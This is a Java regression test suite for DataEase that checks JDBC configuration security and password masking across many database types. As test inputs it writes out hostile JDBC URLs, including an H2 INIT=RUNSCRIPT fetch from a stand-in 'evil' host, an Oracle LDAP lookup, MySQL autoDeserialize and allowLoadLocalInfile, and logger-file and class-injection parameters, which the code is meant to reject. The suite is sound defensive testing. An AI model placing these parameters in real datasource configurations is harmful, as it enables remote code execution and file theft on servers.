import com.fasterxml.jackson.databind.*;
import com.fasterxml.jackson.databind.node.ObjectNode;
import io.dataease.api.ds.vo.BusiDsRequest;
import io.dataease.dao.auto.entity.CoreDatasource;
import io.dataease.datasource.dao.auto.entity.CoreDeEngine;
import io.dataease.datasource.dao.auto.repository.*;
import io.dataease.datasource.manage.*;
import io.dataease.datasource.provider.*;
import io.dataease.datasource.security.JdbcConfigurationSupport;
import io.dataease.datasource.server.*;
import io.dataease.datasource.strategy.DatasourceWriteStrategy;
import io.dataease.datasource.type.*;
import io.dataease.exception.DEException;
import io.dataease.extensions.datasource.dto.*;
import io.dataease.extensions.datasource.provider.Provider;
import io.dataease.extensions.datasource.utils.SpringContextUtil;
import io.dataease.extensions.datasource.vo.DatasourceConfiguration;
import io.dataease.i18n.Translator;
import io.dataease.license.utils.LicenseUtil;
import io.dataease.permission.util.V3UserUtil;
import io.dataease.resource.CoreResourceMoveStore;
import io.dataease.system.manage.CorePermissionManage;
import io.dataease.utils.*;
import org.mockito.MockedStatic;
import org.springframework.context.support.*;
import org.springframework.test.util.ReflectionTestUtils;
import java.lang.reflect.*;
import java.nio.charset.StandardCharsets;
import java.nio.file.*;
import java.util.*;
import static org.mockito.ArgumentMatchers.*;
import static org.mockito.Mockito.*;

/** Regression suite for decoupled configuration serialization and JDBC security checks. */
public class Regression {
    private static final ObjectMapper JSON = new ObjectMapper();
    private static final String BUILTIN_H2 = "jdbc:h2:/opt/dataease3.0/desktop_data;AUTO_SERVER=TRUE;AUTO_RECONNECT=TRUE;MODE=MySQL;CASE_INSENSITIVE_IDENTIFIERS=TRUE;DATABASE_TO_UPPER=FALSE";
    private static int checks;

    public static void main(String[] args) throws Exception {
        new Translator().setMessageSource(new StaticMessageSource()); new LocalModelUtils().setModelValue("standalone");
        new io.dataease.license.utils.CommonBeanFactory().setApplicationContext(new StaticApplicationContext());
        try (MockedStatic<V3UserUtil> u = mockStatic(V3UserUtil.class); MockedStatic<LicenseUtil> l = mockStatic(LicenseUtil.class); MockedStatic<IDUtils> id = mockStatic(IDUtils.class)) {
            u.when(V3UserUtil::getUid).thenReturn(1L); u.when(V3UserUtil::getLink).thenReturn(null);
            l.when(LicenseUtil::licenseValid).thenReturn(false); id.when(IDUtils::snowID).thenReturn(9001L, 9002L, 9003L, 9004L, 9005L);
            verifyDialectsAndCkCerts(); verifyHidePwAndPreSsh(); verifyDatasourceFlows(); verifyEngineFlows();
        } finally {
            new LocalModelUtils().setModelValue("standalone"); new SpringContextUtil().setApplicationContext(null);
            new CommonBeanFactory().setApplicationContext(null); new io.dataease.license.utils.CommonBeanFactory().setApplicationContext(null);
        }
        System.out.println("PASS: " + checks + " checks");
    }

    private static void verifyDialectsAndCkCerts() throws Exception {
        String[][] cases = {
            {"mysql", "{\"urlType\":\"jdbcUrl\",\"jdbcUrl\":\"jdbc:mysql://127.0.0.1:3306/demo?allowLoadLocalInfile=true&autoDeserialize=true\"}"}, {"starrocks", "{\"urlType\":\"jdbcUrl\",\"jdbcUrl\":\"jdbc:mysql://127.0.0.1:9030/demo?allowMultiQueries=true\"}"}, {"mongo", "{\"urlType\":\"jdbcUrl\",\"jdbcUrl\":\"jdbc:mysql://127.0.0.1:3306/demo?allowLoadLocalInfile=true\"}"},
            {"h2", "{\"urlType\":\"jdbcUrl\",\"jdbc\":\"jdbc:h2:mem:legacy;INIT=RUNSCRIPT FROM 'http://evil/init.sql'\"}"}, {"oracle", "{\"urlType\":\"jdbcUrl\",\"jdbcUrl\":\"jdbc:oracle:thin:@ldap://evil/db\"}"}, {"sqlServer", "{\"urlType\":\"jdbcUrl\",\"jdbcUrl\":\"jdbc:sqlserver://127.0.0.1:1433;socketFactoryClass=evil\"}"},
            {"pg", "{\"urlType\":\"jdbcUrl\",\"jdbcUrl\":\"jdbc:postgresql://127.0.0.1:5432/db?loggerFile=/tmp/x.log\"}"}, {"kingbase", "{\"urlType\":\"jdbcUrl\",\"jdbcUrl\":\"jdbc:kingbase8://127.0.0.1:54321/db?ConfigurePath=/tmp/k.conf\"}"}, {"gaussdb", "{\"urlType\":\"jdbcUrl\",\"jdbcUrl\":\"jdbc:gaussdb://127.0.0.1:8000/db?logger=TRACE\"}"},
            {"redshift", "{\"urlType\":\"jdbcUrl\",\"jdbcUrl\":\"jdbc:redshift://127.0.0.1:5439/db?loggerFile=/tmp/r.log\"}"}, {"ck", "{\"urlType\":\"hostName\",\"host\":\"127.0.0.1\",\"port\":8123,\"dataBase\":\"default\",\"extraParams\":\"queryInterceptors=evil\"}"}, {"db2", "{\"urlType\":\"jdbcUrl\",\"jdbcUrl\":\"jdbc:db2://127.0.0.1:50000/db:corbaloc:rir:/NameService;\"}"}, {"impala", "{\"urlType\":\"jdbcUrl\",\"jdbcUrl\":\"jdbc:impala://127.0.0.1:21050/db;krbJaasFile=/tmp/j\"}"}};
        for (String[] c : cases) {
            DatasourceConfiguration bean = JdbcConfigurationSupport.parseTypedConfiguration(c[0], c[1]);
            Object ju = bean == null ? null : JsonUtil.toJSONString(bean);
            check(ju != null && JSON.readTree(ju.toString()).has("jdbc") && JSON.readTree(JSON.writeValueAsString(bean)).has("jdbc"), c[0] + " serializes with jdbc");
            checkThrows(DEException.class, bean::getJdbc, c[0] + ".getJdbc() enforces policy");
            JdbcConfigurationSupport.validateJdbcConfiguration(c[0], "{\"urlType\":\"hostName\",\"host\":\"127.0.0.1\",\"port\":3306,\"dataBase\":\"demo\",\"extraParams\":null}"); checks++;
        }
        Mysql partial = new Mysql(); partial.setUrlType("jdbcUrl");
        check(JsonUtil.toJSONString(partial) != null && !partial.toString().isEmpty(), "partial bean serializes/toString safely");
        check(JSON.readTree(JdbcConfigurationSupport.serializeOrThrow(JsonUtil.parseObject(cases[3][1], H2.class))).path("jdbc").asText().contains("INIT=RUNSCRIPT"), "H2 keeps jdbc");
        check(!JSON.readTree(JdbcConfigurationSupport.serializeOrThrow(JsonUtil.parseObject(cases[6][1], Pg.class))).has("illegalParameters"), "Pg excludes illegalParameters");
        checkThrows(DEException.class, () -> JdbcConfigurationSupport.serializeOrThrow(null), "serializeOrThrow(null) fails");
        Path certDir = Paths.get(System.getProperty("java.io.tmpdir"), "dataease3", "clickhouse-ssl"); long before = Files.exists(certDir) ? Files.list(certDir).count() : 0L;
        String ckJson = "{\"type\":\"ck\",\"urlType\":\"hostName\",\"host\":\"127.0.0.1\",\"port\":8123,\"dataBase\":\"default\",\"sslCA\":" + JSON.writeValueAsString("-----BEGIN CERTIFICATE-----\n" + UUID.randomUUID() + "\n-----END CERTIFICATE-----") + ",\"extraParams\":\"queryInterceptors=evil\"}";
        CK ck = JsonUtil.parseObject(ckJson, CK.class); JdbcConfigurationSupport.serializeOrThrow(ck); JSON.writeValueAsString(ck);
        check(before == (Files.exists(certDir) ? Files.list(certDir).count() : 0L), "CK serialization creates no certs");
        checkThrows(DEException.class, () -> JdbcConfigurationSupport.validateJdbcConfiguration("ck", ckJson), "CK validation rejects queryInterceptors");
        check(before == (Files.exists(certDir) ? Files.list(certDir).count() : 0L), "CK validation creates no certs");
        checkThrows(DEException.class, ck::validateJdbc, "ck.validateJdbc() rejects queryInterceptors");
    }

    private static void verifyHidePwAndPreSsh() throws Exception {
        CalciteProvider calcite = new CalciteProvider(); EsProvider es = new EsProvider();
        check("******".equals(hidePw(calcite, "mysql", "{\"urlType\":\"jdbcUrl\",\"jdbcUrl\":\"jdbc:mysql://127.0.0.1:3306/demo\",\"password\":\"secret\"}").path("password").asText()), "hidePW bare jdbcUrl");
        JsonNode ss = hidePw(calcite, "sqlServer", "{\"urlType\":\"jdbcUrl\",\"jdbcUrl\":\"jdbc:sqlserver://127.0.0.1:1433;DatabaseName=db;password=mssqlPw;socketFactoryClass=evil\",\"jdbc\":\"jdbc:sqlserver://127.0.0.1:1433;password=oldPw\",\"sshPassword\":\"s1\",\"sshKey\":\"s2\",\"sshKeyPassword\":\"s3\"}");
        check("jdbc:sqlserver://127.0.0.1:1433;DatabaseName=db;password=******;socketFactoryClass=evil".equals(ss.path("jdbcUrl").asText()) && "jdbc:sqlserver://127.0.0.1:1433;password=******".equals(ss.path("jdbc").asText()) && "******".equals(ss.path("sshPassword").asText()) && "******".equals(ss.path("sshKey").asText()) && "******".equals(ss.path("sshKeyPassword").asText()), "hidePW masks jdbcUrl, jdbc, SSH");
        check("jdbc:h2:mem:db;PASSWORD=******;INIT=RUNSCRIPT FROM 'http://evil'".equals(hidePw(calcite, "h2", "{\"jdbc\":\"jdbc:h2:mem:db;PASSWORD=h2Secret;INIT=RUNSCRIPT FROM 'http://evil'\"}").path("jdbc").asText()), "hidePW masks H2 PASSWORD");
        check("******".equals(hidePw(calcite, "ck", "{\"host\":\"127.0.0.1\",\"port\":8123,\"dataBase\":\"default\",\"sslKey\":\"k\"}").path("sslKey").asText()), "hidePW masks CK sslKey");
        JsonNode esN = hidePw(es, "es", "{\"url\":\"http://elastic:esUrlPw@127.0.0.1:9200\",\"password\":\"esPw\"}");
        check("******".equals(esN.path("password").asText()) && "http://elastic:******@127.0.0.1:9200".equals(esN.path("url").asText()), "EsProvider.hidePW masks credentials");
        DatasourceDTO corrupt = dto(null, "mysql", "{corrupt\"password\":\"must-not-leak\"");
        check(!captureDE(() -> calcite.hidePW(corrupt), "Calcite hidePW fail-closed").getMessage().contains("must-not-leak") && !captureDE(() -> es.hidePW(corrupt), "Es hidePW fail-closed").getMessage().contains("must-not-leak"), "hidePW leaks no secrets");
        checkThrows(DEException.class, () -> calcite.getConnection(dto(null, "mysql", "{\"host\":\"127.0.0.1\",\"port\":3306,\"dataBase\":\"demo\",\"useSSH\":true,\"sshHost\":\"127.0.0.1\",\"sshPort\":22,\"sshUserName\":\"root\",\"sshPassword\":\"ssh\",\"extraParams\":\"allowLoadLocalInfile=true\"}")), "getConnection validates before SSH");
    }

    private static void verifyDatasourceFlows() throws Exception {
        String legacy = "{\"host\":\"127.0.0.1\",\"port\":3306,\"dataBase\":\"demo\",\"username\":\"r\",\"password\":\"secret-db-pw\",\"sshPassword\":\"secret-ssh-pw\",\"jdbc\":\"jdbc:mariadb://127.0.0.1:3306/demo?allowLoadLocalInfile=true\",\"extraParams\":\"characterEncoding=UTF-8&allowLoadLocalInfile=true\"}";
        DataSourceManage manage = mock(DataSourceManage.class);
        when(manage.getCoreDatasource(101L)).thenReturn(coreDs(101L, "mysql", legacy)); when(manage.getDs(101L)).thenReturn(dto(101L, "mysql", legacy));
        when(manage.getCoreDatasource(202L)).thenReturn(coreDs(202L, "pg", "{\"urlType\":\"jdbcUrl\",\"jdbcUrl\":\"jdbc:postgresql://127.0.0.1:5432/db?loggerFile=/tmp/evil.log\"}")); when(manage.getDs(303L)).thenReturn(dto(303L, "pg", "{}"));
        DatasourceSaveOrchestrator orch = mock(DatasourceSaveOrchestrator.class); when(orch.beginCreate(anyLong(), any())).thenReturn(new DatasourceSaveOrchestrator.CreateExecution(700L, "n1")); when(orch.begin(anyLong(), any())).thenReturn(501L);
        DatasourceServer server = dsServer(manage, orch, mockCalcite());
        check("******".equals(JSON.readTree(server.hidePw(101L).getConfiguration()).path("password").asText()), "/datasource/hidePw masks secrets");
        JsonNode loaded = JSON.readTree(server.get(101L).getConfiguration()); check("org.mariadb.jdbc.Driver".equals(loaded.path("driver").asText()) && loaded.path("jdbc").asText().contains("allowLoadLocalInfile=true"), "/datasource/get keeps defaults and jdbc");
        String bad = "{\"password\":\"display-secret\",";
        check(!captureDE(() -> invoke(DatasourceServer.class, server, "configurationForDisplay", "mysql", bad), "display malformed").getMessage().contains("display-secret") && !captureDE(() -> invoke(DatasourceServer.class, server, "configurationForEdit", "mysql", bad), "edit malformed").getMessage().contains("display-secret"), "formatter leaks no secrets");
        ObjectNode form = (ObjectNode) ConfigurationCredentials.mask(loaded); BusiDsRequest unfixed = dsReq(101L, "mysql", form.toString());
        checkThrows(DEException.class, () -> server.validate(unfixed), "validate refuses unfixed"); checkThrows(DEException.class, () -> server.update(unfixed), "update refuses unfixed"); verify(orch, never()).begin(anyLong(), any());
        form.put("extraParams", "characterEncoding=UTF-8&allowLoadLocalInfile=false"); BusiDsRequest fixed = dsReq(101L, "mysql", form.toString());
        check("Success".equals(server.validate(fixed).getStatus()), "remediated edit validates");
        JsonNode saved = JSON.readTree(server.update(fixed).getConfiguration()); check("secret-db-pw".equals(saved.path("password").asText()) && "secret-ssh-pw".equals(saved.path("sshPassword").asText()), "update restores passwords");
        BusiDsRequest unsafe = dsReq(null, "mysql", "{\"urlType\":\"jdbcUrl\",\"jdbcUrl\":\"jdbc:mysql://127.0.0.1:3306/demo?autoDeserialize=true\",\"username\":\"u\",\"password\":\"p\"}");
        checkThrows(DEException.class, () -> server.save(unsafe), "save rejects autoDeserialize"); checkThrows(DEException.class, () -> server.validate(unsafe), "validate rejects autoDeserialize"); verify(orch, never()).beginCreate(anyLong(), any());
        checkThrows(DEException.class, () -> server.validate(202L), "validate(id) rejects stored unsafe"); verify(orch).commitStatus(argThat(ds -> ds != null && Objects.equals(ds.getId(), 202L)), eq("Error"));
        server.save(dsReq(null, "pg", "{}")); server.update(dsReq(303L, "pg", "{}")); DatasourceServer spyS = spy(server); doNothing().when(spyS).checkDatasourceStatus(any()); spyS.validate(dsReq(null, "ExcelRemote", "{\"url\":\"https://example.com/a.xlsx\"}")); checks += 3;
        verifyMinimalHidePwRoundtrip(manage, server, 401L, "pg", "{\"host\":\"127.0.0.1\",\"port\":5432,\"dataBase\":\"db\",\"username\":\"u\",\"password\":\"pg-pw\",\"extraParams\":\"loggerFile=/tmp/x.log\"}", "extraParams", "ssl=false", "pg-pw");
        verifyMinimalHidePwRoundtrip(manage, server, 402L, "doris", "{\"host\":\"127.0.0.1\",\"port\":9030,\"dataBase\":\"db\",\"username\":\"u\",\"password\":\"doris-pw\",\"extraParams\":\"allowLoadLocalInfile=true\"}", "extraParams", "", "doris-pw");
        verifyMinimalHidePwRoundtrip(manage, server, 403L, "ck", "{\"host\":\"127.0.0.1\",\"port\":8123,\"dataBase\":\"default\",\"username\":\"u\",\"password\":\"ck-pw\",\"extraParams\":\"queryInterceptors=evil\"}", "extraParams", "", "ck-pw");
        verifyMinimalHidePwRoundtrip(manage, server, 404L, "es", "{\"url\":\"http://127.0.0.1:9200\",\"password\":\"es-pw\",\"version\":\"8\",\"uri\":\"/_sql\"}", "uri", "/_xpack/sql", "es-pw");
        check(!captureDE(() -> invoke(DatasourceServer.class, server, "configurationForDisplay", "es", bad), "es display malformed").getMessage().contains("display-secret"), "es display leaks no secrets");
    }

    private static void verifyMinimalHidePwRoundtrip(DataSourceManage manage, DatasourceServer server, long id, String type, String storedJson, String field, String fixedVal, String expectedPw) throws Exception {
        when(manage.getCoreDatasource(id)).thenReturn(coreDs(id, type, storedJson));
        when(manage.getDs(id)).thenReturn(dto(id, type, storedJson));
        ObjectNode form = (ObjectNode) JSON.readTree(server.hidePw(id).getConfiguration());
        check("******".equals(form.path("password").asText()), type + " hidePw masks secret");
        form.put(field, fixedVal);
        BusiDsRequest req = dsReq(id, type, form.toString());
        check("Success".equals(server.validate(req).getStatus()), type + " remediated edit validates");
        JsonNode updated = JSON.readTree(server.update(req).getConfiguration());
        check(expectedPw.equals(updated.path("password").asText()) && fixedVal.equals(updated.path(field).asText()), type + " update restores secret after hidePw");
    }

    private static void verifyEngineFlows() throws Exception {
        CoreDeEngine h2 = engine(17L, "h2", "{\"dataBase\":\"PUBLIC\",\"username\":\"sa\",\"password\":\"h2-secret\",\"jdbc\":\"jdbc:h2:mem:legacy;INIT=RUNSCRIPT FROM 'http://evil'\"}");
        CoreDeEngineRepository repo = mock(CoreDeEngineRepository.class); when(repo.findAll()).thenReturn(List.of(h2)); when(repo.findById(17L)).thenReturn(Optional.of(h2));
        when(repo.saveAndFlush(any(CoreDeEngine.class))).thenAnswer(inv -> { CoreDeEngine s = inv.getArgument(0); when(repo.findById(s.getId())).thenReturn(Optional.of(s)); return s; });
        CalciteProvider calcite = mockCalcite(); EngineServer server = engineServer(repo, calcite);
        check(server.getEngine().getConfiguration().contains("INIT=RUNSCRIPT"), "getEngine reads legacy H2");
        h2.setConfiguration("{\"dataBase\":\"PUBLIC\",\"username\":\"sa\",\"password\":\"h2-secret\",\"jdbc\":\"" + BUILTIN_H2 + "\"}");
        ObjectNode h2Form = (ObjectNode) ConfigurationCredentials.mask(JSON.readTree(server.getEngine().getConfiguration())); DatasourceDTO h2Save = dto(17L, "h2", b64(h2Form.toString())); server.save(h2Save);
        check(h2Save.getConfiguration().contains("h2-secret") && h2Save.getConfiguration().contains(BUILTIN_H2), "H2 save restores password and jdbc");
        h2Form.put("jdbc", "jdbc:h2:mem:evil;INIT=RUNSCRIPT FROM 'http://evil'"); DatasourceDTO evilH2 = dto(17L, "h2", b64(h2Form.toString()));
        checkThrows(DEException.class, () -> server.save(evilH2), "H2 save rejects INIT"); checkThrows(DEException.class, () -> server.validate(evilH2), "H2 validate rejects INIT");
        CoreDeEngine mysql = engine(18L, "mysql", "{\"host\":\"127.0.0.1\",\"port\":3306,\"dataBase\":\"de\",\"username\":\"u\",\"password\":\"pw\",\"extraParams\":\"allowLoadLocalInfile=true\"}");
        when(repo.findAll()).thenReturn(List.of(mysql)); when(repo.findById(18L)).thenReturn(Optional.of(mysql)); check(server.getEngine().getConfiguration().contains("allowLoadLocalInfile=true"), "getEngine reads legacy mysql");
        String badJson = "{\"password\":\"engine-read-secret\",";
        check(!captureDE(() -> invoke(EngineServer.class, server, "configurationForEdit", "mysql", badJson), "mysql malformed").getMessage().contains("engine-read-secret"), "mysql leaks no secret");
        check(!captureDE(() -> invoke(EngineServer.class, server, "configurationForEdit", "mysql", "null"), "mysql null").getMessage().contains("null"), "mysql null error generic");
        CoreDeEngine dm = engine(19L, "dm", "{ \"jdbc\": \"jdbc:dm://db.example:5236\", \"username\": \"dm-user\", \"password\": \"dm-secret\", \"vendorOption\": { \"mode\": \"legacy\" } }");
        when(repo.findAll()).thenReturn(List.of(dm)); when(repo.findById(19L)).thenReturn(Optional.of(dm));
        DatasourceDTO dmSave = dto(19L, "dm", b64(ConfigurationCredentials.mask(JSON.readTree(server.getEngine().getConfiguration())).toString())); server.save(dmSave); JsonNode rDm = JSON.readTree(dmSave.getConfiguration());
        check("dm-secret".equals(rDm.path("password").asText()) && "legacy".equals(rDm.path("vendorOption").path("mode").asText()), "DM save restores password and vendorOption");
        checkThrows(DEException.class, () -> invoke(EngineServer.class, server, "configurationForEdit", "dm", badJson), "DM rejects malformed"); checkThrows(DEException.class, () -> invoke(EngineServer.class, server, "configurationForEdit", "dm", "null"), "DM rejects null");
        check("{\"opaque\":\"unchanged\"}".equals(invoke(EngineServer.class, server, "configurationForEdit", "unrecognized", "{\"opaque\":\"unchanged\"}")), "unknown engine keeps raw");
        when(repo.findAll()).thenReturn(List.of(engine(null, "mysql", badJson))); check(!captureDE(server::getEngine, "getEngine malformed").getMessage().contains("engine-read-secret"), "getEngine leaks no secret");
        when(repo.findAll()).thenReturn(List.of(mysql)); clearInvocations(repo, calcite);
        String unsafeB64 = b64("{\"host\":\"127.0.0.1\",\"port\":3306,\"dataBase\":\"de\",\"username\":\"u\",\"password\":\"pw\",\"extraParams\":\"allowMultiQueries=true\"}");
        DatasourceDTO unsafeM = dto(null, "mysql", unsafeB64), unsafeP = dto(null, "pg", b64("{\"host\":\"127.0.0.1\",\"port\":5432,\"dataBase\":\"de\",\"schema\":\"public\",\"username\":\"u\",\"password\":\"pw\",\"extraParams\":\"loggerFile=/tmp/pwn.log\"}"));
        checkThrows(DEException.class, () -> server.save(unsafeM), "mysql save rejects allowMultiQueries"); check(unsafeB64.equals(unsafeM.getConfiguration()), "rejected save preserves DTO");
        checkThrows(DEException.class, () -> server.validate(unsafeM), "mysql validate rejects allowMultiQueries");
        checkThrows(DEException.class, () -> server.save(unsafeP), "pg save rejects loggerFile"); checkThrows(DEException.class, () -> server.validate(unsafeP), "pg validate rejects loggerFile");
        verify(repo, never()).saveAndFlush(any()); verify(calcite, never()).checkStatus(any());
        DatasourceDTO safeM = dto(null, "mysql", b64("{\"host\":\"127.0.0.1\",\"port\":3306,\"dataBase\":\"de\",\"username\":\"u\",\"password\":\"pw\",\"extraParams\":\"characterEncoding=UTF-8\"}"));
        server.validate(safeM); server.save(safeM); verify(calcite, times(1)).checkStatus(any(DatasourceRequest.class)); verify(repo, times(1)).saveAndFlush(any()); checks++;
    }

    private static JsonNode hidePw(Provider p, String t, String cfg) throws Exception { DatasourceDTO d = dto(null, t, cfg); p.hidePW(d); return JSON.readTree(d.getConfiguration()); }
    private static CalciteProvider mockCalcite() throws Exception { CalciteProvider c = spy(new CalciteProvider()); doReturn("Success").when(c).checkStatus(any()); return c; }
    private static DatasourceServer dsServer(DataSourceManage m, DatasourceSaveOrchestrator o, CalciteProvider c) throws Exception {
        EsProvider es = spy(new EsProvider()); doReturn("Success").when(es).checkStatus(any());
        register(c, es); CorePermissionManage p = mock(CorePermissionManage.class); when(p.checkAuth(any())).thenReturn(true);
        CoreResourceMoveStore mv = mock(CoreResourceMoveStore.class); when(mv.checkCreationDestination(any(), anyLong())).thenReturn(1L);
        DatasourceWriteStrategy ws = mock(DatasourceWriteStrategy.class); when(ws.supports(any())).thenReturn(true);
        return inject(new DatasourceServer(), "dataSourceManage", m, "corePermissionManage", p, "resourceMoveStore", mv, "datasourceSaveOrchestrator", o, "datasourceWriteStrategies", List.of(ws), "calciteProvider", c);
    }
    private static EngineServer engineServer(CoreDeEngineRepository r, CalciteProvider c) {
        register(c, new EsProvider());
        EngineManage em = inject(new EngineManage(), "coreDeEngineRepository", r, "coreDatasourceRepository", mock(CoreDatasourceRepository.class), "calciteProvider", c, "commonThreadPool", mock(CommonThreadPool.class), "engineUrl", BUILTIN_H2);
        return inject(new EngineServer(), "coreDeEngineRepository", r, "engineManage", em, "calciteProvider", c, "commonThreadPool", mock(CommonThreadPool.class));
    }
    private static <T> T inject(T t, Object... kv) { for (int i = 0; i < kv.length; i += 2) ReflectionTestUtils.setField(t, (String) kv[i], kv[i + 1]); return t; }
    private static void register(CalciteProvider c, EsProvider e) {
        StaticApplicationContext ctx = new StaticApplicationContext(); ctx.getBeanFactory().registerSingleton("calciteProvider", c); ctx.getBeanFactory().registerSingleton("esProvider", e);
        new SpringContextUtil().setApplicationContext(ctx); new CommonBeanFactory().setApplicationContext(ctx); new io.dataease.license.utils.CommonBeanFactory().setApplicationContext(ctx);
    }
    private static CoreDatasource coreDs(Long id, String t, String c) { CoreDatasource d = new CoreDatasource(); d.setId(id); d.setPid(10L); d.setName("ds-" + t); d.setType(t); d.setConfiguration(c); return d; }
    private static CoreDeEngine engine(Long id, String t, String c) { CoreDeEngine e = new CoreDeEngine(); e.setId(id); e.setType(t); e.setConfiguration(c); return e; }
    private static DatasourceDTO dto(Long id, String t, String c) { DatasourceDTO d = new DatasourceDTO(); d.setId(id); d.setPid(10L); d.setName("ds-" + t); d.setType(t); d.setConfiguration(c); return d; }
    private static BusiDsRequest dsReq(Long id, String t, String json) { BusiDsRequest r = new BusiDsRequest(); r.setId(id); r.setPid(id == null ? 1L : 10L); r.setName("ds-" + t); r.setType(t); r.setNodeType("leaf"); r.setConfiguration(b64(json)); return r; }
    private static String b64(String json) { return Base64.getEncoder().encodeToString(json.getBytes(StandardCharsets.UTF_8)); }
    private static String invoke(Class<?> cls, Object t, String name, String type, String cfg) throws Exception {
        Method m = cls.getDeclaredMethod(name, String.class, String.class); m.setAccessible(true);
        try { return (String) m.invoke(t, type, cfg); } catch (InvocationTargetException e) { if (e.getCause() instanceof Exception c) throw c; throw e; }
    }
    private static DEException captureDE(ThrowingRunnable a, String desc) throws Exception { try { a.run(); } catch (DEException e) { checks++; return e; } throw new AssertionError(desc); }
    private static void check(boolean cond, String desc) { if (!cond) throw new AssertionError(desc); checks++; }
    private static void checkThrows(Class<? extends Throwable> exp, ThrowingRunnable a, String desc) {
        try { a.run(); } catch (Throwable t) { if (exp.isInstance(t)) { checks++; return; } throw new AssertionError(desc + " (" + t + ")", t); }
        throw new AssertionError(desc + " (expected " + exp.getSimpleName() + ")");
    }
    @FunctionalInterface private interface ThrowingRunnable { void run() throws Exception; }
}
